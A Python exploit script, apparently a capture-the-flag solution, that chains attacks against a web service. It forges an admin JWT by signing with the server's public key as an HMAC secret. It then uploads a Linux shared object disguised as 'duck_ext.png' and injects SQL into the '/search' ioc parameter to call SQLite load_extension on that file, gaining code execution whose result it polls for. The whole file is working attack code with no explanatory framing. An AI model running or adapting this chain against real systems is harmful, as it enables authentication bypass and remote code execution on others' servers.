#!/usr/bin/env python3
import argparse
import base64
import hashlib
import hmac
import json
import mimetypes
import random
import string
import time
from typing import Optional
import urllib.error
import urllib.parse
import urllib.request


def b64u(raw: bytes) -> bytes:
    return base64.urlsafe_b64encode(raw).rstrip(b"=")


def forge_admin_token(base_url: str) -> str:
    pubkey = http_get(base_url + "/pubkey")
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"sub": "admin", "role": "admin"}
    signing_input = (
        b64u(json.dumps(header, separators=(",", ":")).encode())
        + b"."
        + b64u(json.dumps(payload, separators=(",", ":")).encode())
    )
    sig = hmac.new(pubkey, signing_input, hashlib.sha256).digest()
    return (signing_input + b"." + b64u(sig)).decode()


def http_get(url: str, token: Optional[str] = None) -> bytes:
    headers = {}
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, headers=headers)
    with urllib.request.urlopen(req, timeout=10) as resp:
        return resp.read()


def http_json(url: str, token: Optional[str] = None):
    return json.loads(http_get(url, token).decode())


def multipart_upload(url: str, token: str, field: str, filename: str, data: bytes):
    boundary = "----duck" + "".join(random.choice(string.ascii_letters) for _ in range(16))
    ctype = mimetypes.guess_type(filename)[0] or "application/octet-stream"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
        f"Content-Type: {ctype}\r\n\r\n"
    ).encode() + data + f"\r\n--{boundary}--\r\n".encode()
    req = urllib.request.Request(
        url,
        data=body,
        headers={
            "Authorization": "Bearer " + token,
            "Content-Type": "multipart/form-data; boundary=" + boundary,
            "Content-Length": str(len(body)),
        },
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=20) as resp:
        return json.loads(resp.read().decode())


def sql_string_expr(text: str) -> str:
    # SQLite format("%c", 47) returns "4", not "/". Keep every argument
    # literal at length <= 2 and let format("%s...") glue the real string.
    if not text:
        return '""'
    chunks = [text[i:i + 2] for i in range(0, len(text), 2)]
    template = "%s" * len(chunks)
    args = ",".join(f'"{chunk.replace(chr(34), chr(34) * 2)}"' for chunk in chunks)
    return f'format("{template}",{args})'


def trigger_extension(base_url: str, token: str, uploaded_path: str):
    payload = (
        "0 or load_extension("
        + sql_string_expr(uploaded_path)
        + ","
        + sql_string_expr("sqlite3_extension_init")
        + ")"
    )
    url = base_url + "/search?" + urllib.parse.urlencode({"ioc": payload})
    try:
        body = http_get(url, token)
        print("[+] SQL response:", body.decode(errors="replace"))
    except urllib.error.HTTPError as exc:
        body = exc.read().decode(errors="replace")
        raise RuntimeError(f"SQL trigger failed: HTTP {exc.code}: {body}") from exc


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base_url", help="target base URL, e.g. http://127.0.0.1:5000")
    parser.add_argument("--so", default="duck_ext.png", help="Linux shared object to upload")
    args = parser.parse_args()

    base_url = args.base_url.rstrip("/")
    with open(args.so, "rb") as fh:
        so_data = fh.read()

    token = forge_admin_token(base_url)
    print("[+] forged admin JWT")

    upload = multipart_upload(base_url + "/upload", token, "file", "duck_ext.png", so_data)
    artifact_id = upload["id"]
    stored_path = f"/tmp/evidence/{artifact_id}-duck_ext.png"
    print("[+] uploaded extension to", stored_path)

    trigger_extension(base_url, token, stored_path)
    print("[+] waiting for root agent")

    for _ in range(10):
        time.sleep(1)
        try:
            result = http_json(base_url + "/api/v1/knowledge/result")
        except Exception:
            continue
        print(result.get("body", result))
        return
    raise SystemExit("[-] result.txt was not created")


if __name__ == "__main__":
    main()
